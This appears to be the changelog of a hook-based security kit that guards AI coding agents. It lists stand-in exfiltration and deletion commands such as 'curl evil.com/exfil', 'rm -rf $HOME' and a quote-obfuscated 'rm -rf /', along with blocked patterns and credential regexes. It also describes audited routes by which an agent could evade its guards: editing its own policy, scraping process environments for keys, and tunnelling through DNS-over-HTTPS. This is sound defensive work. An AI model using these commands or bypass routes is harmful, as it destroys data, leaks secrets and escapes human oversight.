# Changelog

All notable changes to this project will be documented in this file.
Format follows [Keep a Changelog](https://keepachangelog.com/en/1.1.0/).
Versioning follows [SemVer](https://semver.org/).

## [0.4.0] — 2026-07-03

Two confirmed egress/destruction bypasses closed, plus an operator command
trust mechanism. An adversarial audit piped crafted tool calls through the
live hooks and found ordinary command forms — not exotic evasion — slipping
the regex tiers in the default profile.

### Fixed

- **network-egress: schemeless and uppercase-scheme URLs are no longer
  ignored.** `curl evil.com/exfil` (curl defaults to `http://`) and
  `curl HTTPS://evil.com` both previously extracted no domain and passed
  through as if they were `curl --help` — a trivial exfiltration hole, and
  one the sandbox does not backstop because curl is intentionally kept
  networked. The URL scheme match is now case-insensitive, curl/wget bare
  hostnames are extracted (with a file-extension filter so `--cacert ca.pem`
  is not misread as a host), and a curl/wget whose target is an unresolvable
  variable/substitution is blocked as unverifiable.
- **deny-destructive: variable, subshell, and reversed-flag delete targets
  are now caught.** `rm -rf $HOME`, `rm -rf "$HOME"`, `rm -rf "$(pwd)"`,
  `rm --force --recursive /tmp/x` (long flags in either order) and `rm -Rf /`
  (capital-R recursive) all previously slipped the tier-1 regex. Since the
  default `standard` sandbox mounts the filesystem read-write, those actually
  executed. Recursive-force `rm` at a `/`~ literal, a `.`/`..` target, a
  wildcard, or a variable/substitution target is now blocked (the variable
  form is a warn-stop pointing at `!` / the command-allowlist; the target is
  anchored to the immediate argument so `rm -rf ./build && echo $DONE` is
  not a false positive).

### Added

- **Operator command-allowlist** (`~/.claude/command-allowlist.json`) — the
  persistent "it's blocked but I say run it" escape hatch you asked for.
  `deny-destructive.js` and `network-egress.js` consult it and pass a command
  that exactly matches an `allowedCommands` entry (whitespace-normalized) or
  any `allowedPatterns` regex, overriding even a hard block. For a one-off,
  `! <command>` in Claude Code is still the zero-config path.
- **`scripts/allow-command.js`** — CLI to manage the command-allowlist:
  add exact commands or `--pattern` regexes, `--list`, `--dry-run`, `--yes`,
  timestamped backup before every write. `npm run allow-command`.
- **command-allowlist is write-protected on every surface.** The new file is
  added to `file-access.js`, `sandbox-exec.js`, and `mcp-guard.js` protected
  lists, so a (possibly prompt-injected) agent cannot allowlist its own
  command. The trust anchor is the operator editing a protected file outside
  the session — identical to how `!` works.
- **mcp-guard now protects the kit's own config files.** Previously
  `mcp-guard.js` blocked only `/etc/*` absolute paths — an MCP filesystem
  tool could rewrite `network-allowlist.json`, the policy files, or the audit
  log, routing around the meta-attack closure that already covered the
  Bash/file surfaces. All hardening config files are now blocked on the MCP
  surface too.

### Changed

- **sandbox-exec stands down under Claude Code's native sandbox.** When a
  project sets `CLAUDE_NATIVE_SANDBOX=1`, the hook passes the command through
  unwrapped instead of nesting bwrap inside the native sandbox's bwrap (which
  fails at the kernel). All other hooks stay active for defense in depth. The
  WSL2 tmpfs target resolution was also refactored so a symlinked credential
  dir can never reach the mount step and abort the whole sandbox.

### Tests

Test count: **201** (up from 184). 17 new tests cover the schemeless/
uppercase/dynamic egress cases, the `rm` indirection cases (with a
false-positive guard), the operator override (exact + pattern, and that a
non-listed command still blocks), and command-allowlist tamper protection
across the file, Bash, and MCP surfaces.

## [0.3.1] — 2026-05-14

Operator ergonomics — additive only, no policy changes.

### Added

- **`scripts/test-domain.js`** — CLI that reports whether a given domain
  would be allowed by the current `network-allowlist.json`, and which
  entry matched (exact or subdomain). Exit 0 if all domains pass, 1 if
  any are blocked. Suitable for scripts: `test-domain api.foo.com && curl ...`.
- **`scripts/allow-domain.js`** — CLI that adds one or more domains to the
  allowlist. Idempotent (skips already-covered exact and subdomain matches),
  sorts the result alphabetically, creates a timestamped backup before
  writing, supports `--yes` (skip confirmation) and `--dry-run` (preview
  only). Wildcard input like `*.foo.com` is rewritten to `foo.com` since
  the matcher already includes subdomains of any listed parent.
- **`scripts/lib/domain-match.js`** — shared matching library used by both
  CLIs and tests. Carries a drift warning that `hooks/network-egress.js`
  intentionally inlines the same logic to avoid require dependencies on the
  security-critical path.
- **`install.sh`** now installs the three CLI files to `~/.claude/scripts/`
  (and `~/.claude/scripts/lib/`). Existing personal copies are backed up
  to `*.bak.<timestamp>` before being overwritten with the kit version,
  matching how `settings.json` upgrades work.
- **`uninstall.sh`** now removes the CLI scripts and shared lib (with a
  note that `*.bak.*` files are kept and can be cleaned up manually).
- **`package.json`** scripts: `npm run test-domain` and `npm run allow-domain`
  for invoking the CLIs from the repo without aliases.
- **README "Operator CLI" section** — documents both tools, usage,
  recommended aliases, and the wildcard-rewrite convention.

### Tests

Test count: **184** (up from 170). 14 new tests cover both CLIs:
exact/subdomain match exit codes, mixed-input behavior, idempotent adds,
wildcard rewrite, backup creation, dry-run no-op, alphabetical sort,
preserves other allowlist fields (allowLocalhost, etc.), invalid-domain
validation, usage error.

## [0.3.0] — 2026-05-14

This release closes the audit findings from v0.2.0: meta-attack on the kit
itself, /proc disclosure, expanded destructive and credential coverage, and
tamper-evident audit logging.

### Added

- **Meta-attack closure** — `file-access` and `sandbox-exec` now block writes
  to `~/.claude/scripts/hooks/`, `~/.claude/settings.json`,
  `~/.claude/settings.local.json`, `~/.claude/file-access-policy.json`,
  `~/.claude/network-allowlist.json`, `~/.claude/mcp-policy.json`,
  `~/.claude/audit.log`, and `~/.claude/audit.log.1`. An agent can no longer
  silently weaken the kit by editing its own config or hooks. The operator
  edits these files outside agent sessions.
- **PID namespace isolation** — `sandbox-exec` adds `--unshare-pid` so the
  sandbox only sees its own PID 1. Closes `/proc/<pid>/environ` env-var
  scraping across host processes (a common path to API keys). Opt out with
  `sandboxUnsharePid: false` in `file-access-policy.json`.
- **Tamper-evident audit log** — `audit-log` chains every entry to the
  previous one with SHA-256. Each line carries `prev` (hash of the prior
  entry) and `hash` (over the entry's own content). Modifying or deleting
  entries breaks the chain.
- **Audit log verifier CLI** — `node scripts/verify-audit.js` walks the
  chain and reports any breaks (content tampering, deletions, reorderings).
  Exit code 0 = intact, 1 = broken.
- **DoH provider warning** — `network-egress` checks the allowlist at every
  invocation and warns to stderr if a known DNS-over-HTTPS provider
  (`cloudflare-dns.com`, `dns.google`, `dns.quad9.net`, etc.) is present.
  These can be used as covert exfiltration channels via DNS tunneling.
  Suppress with `allowDohProviders: true` in the allowlist.
- **Expanded destructive patterns** in `deny-destructive`:
  `rm -rf .`, `rm -rf ./*`, `rm -rf ..`, `find -delete`, `find -exec rm`,
  `find -exec shred/unlink/truncate`, `truncate -s 0`, `unlink`,
  `mv ... /dev/null`, `git filter-repo`, `git filter-branch`,
  `git rebase -i`, `git clean -fdx` (and any -f-cluster variant),
  permissive chmod beyond just 777 (any 6/7 last digit), `chmod +w`/`chown`
  on system paths (`/etc`, `/usr`, `/bin`, `/sbin`, `/root`, `/var`),
  shell-RC tampering (`>> ~/.bashrc`, `~/.zshrc`, `~/.profile`,
  `~/.bash_profile`, `~/.zprofile`, `fish/config.fish`), `crontab -e`,
  and `git restore --source` overwriting working tree.
- **Expanded secret patterns** in both `secret-scan` and `mcp-guard`:
  Google API keys (`AIza...`), GCP service account JSON
  (`"type":"service_account"..."private_key":"-----BEGIN`), GCP OAuth
  client secrets (`GOCSPX-...`), Azure storage keys (`AccountKey=`) and
  full connection strings, npm publish tokens (`npm_...`), HuggingFace
  tokens (`hf_...`), Slack incoming webhook URLs
  (`hooks.slack.com/services/...`), and structural JWT detection
  (`eyJ...eyJ...sig`).
- **Generic MCP param scanning** — `mcp-guard` now scans every string value
  of length ≥ 16 for credential patterns regardless of which param name it
  sits under. Closes the gap where an MCP server uses an unusual key like
  `data_blob` and a credential would slip past the named-key buckets.
- **Broader MCP param-name buckets** — added `endpoint_url`, `target_address`,
  `host`, `hostname`, `origin`, `destination`, `base_url` (URL bucket);
  `src`, `dst`, `from`, `to`, `output_path`, `input_path`, `target_path`,
  `project_path`, `workspace_path` (path bucket); `params`, `args`,
  `arguments`, `request`, `payload`, `options`, `config`, `input`,
  `metadata` (content bucket).
- **THREAT_MODEL.md** — explicit per-tier coverage of what the kit defends
  against and what it does not. Read before deploying.
- **SECURITY.md** — responsible disclosure policy and channel.

### Changed

- `network-egress` now reads `allowDohProviders` from
  `network-allowlist.json` to suppress the DoH warning when the operator
  has intentionally allowed a DoH provider.
- `audit-log` now uses `crypto` to compute SHA-256 hashes; entries include
  `prev` and `hash` fields. Old log entries (without these fields) are
  flagged by the verifier as `missing-chain-fields`. To start a new chain
  cleanly, delete `~/.claude/audit.log` and `~/.claude/audit.log.1` while
  no agent session is running.
- `profiles/readonly.json` matcher now includes `MultiEdit` (from v0.2.0
  patch).

### Security

The combination of the meta-attack closure and PID-namespace isolation
materially raises the floor against a determined adversary with source
knowledge. Two specific exploit paths from the v0.2.0 audit are closed:
agent-rewrites-its-own-policy, and agent-scrapes-other-process-environ.

The hash chain on the audit log makes post-incident forensics
trustworthy: an agent that tries to cover its tracks by editing the log
breaks the chain at the modified entry, and `verify-audit.js` will point
at exactly which line was touched.

### Tests

Test count: **170** (up from 107). New coverage includes meta-attack
closure (11 tests), `--unshare-pid` (2 tests), expanded destructive
patterns (27 tests), expanded secret patterns (8 tests), generic MCP
param scanning (5 tests), DoH warning (4 tests), and audit log hash
chain plus verifier CLI (6 tests).

## [0.2.0] — 2026-04-12

### Added

- **mcp-guard** hook — inspects MCP tool inputs for sensitive paths,
  disallowed URLs, and embedded credentials. Closes the gap where agents
  could exfiltrate or destruct via MCP servers without touching Bash or
  file tools.
- **Obfuscation detection tier** in `deny-destructive` — base64 decode
  pipes, eval substitution, hex/escape payloads, command-substitution
  wrappers around network/eval primitives.
- **Quote normalization** in `deny-destructive` —
  iteratively strips paired quotes so `"r""m" -rf /` reduces to `rm -rf /`.
- **Network namespace isolation** (`--unshare-net`) — strict-mode sandbox
  drops non-network commands into an empty netns, defeating disguised
  egress that doesn't go through `curl`/`wget`.
- **Extended Bash path extraction** — `file-access` recognizes `awk`,
  `sed`, `grep`, `rg`, `find`, `jq`, scripting interpreters, and recurses
  into `$(...)` and backtick substitutions.
- **WSL2 symlink hardening** — credential dirs symlinked to the Windows
  side (`/mnt/c/Users/<name>/.azure`, `.gcloud`, `.kube`) are resolved
  via realpath before tmpfs mounts; the sandbox infers Windows user
  bases to overlay credential dirs that exist on the Windows side too.
- **Design-token false-positive fix** — credential-name regex now requires
  a config/data extension, so `tokens.css`, `secrets.ts`, `apikeys.py`
  pass through as source files; real credential files like `tokens.json`
  still block.
- **Test-fixture exception** for the PEM marker in `__tests__/`,
  `fixtures/`, `*.test.*` paths.
- **Profiles** — `standard.json`, `strict.json`, `readonly.json` for
  preset permission levels.
- **Uninstaller** — `uninstall.sh` with backup restore, surgical hook
  removal by ID, and config-cleanup prompts.

### Changed

- Installer now merges into existing `settings.json`, deduplicating by
  hook ID and by underlying script filename so re-runs are idempotent.

## [0.1.0] — 2026-04-08

Initial release. Six hooks: `sandbox-exec`, `deny-destructive`,
`network-egress`, `git-guard`, `file-access`, `secret-scan`, plus
`audit-log` (PostToolUse).
